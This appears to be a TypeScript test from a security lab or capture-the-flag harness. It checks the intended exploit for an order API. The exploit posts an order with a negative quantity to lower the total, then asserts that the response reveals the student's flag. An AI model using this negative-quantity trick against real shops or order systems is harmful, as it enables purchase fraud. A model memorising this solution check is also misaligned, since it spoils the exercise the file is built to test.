import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const r = await c.post('/api/quick-order', {
    lines: [
      { item: 'console', quantity: 1 },
      { item: 'hoodie', quantity: -9 },
    ],
  });
  assert(r.status < 300, 'exploit response status ' + r.status);
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 200),
  );
}
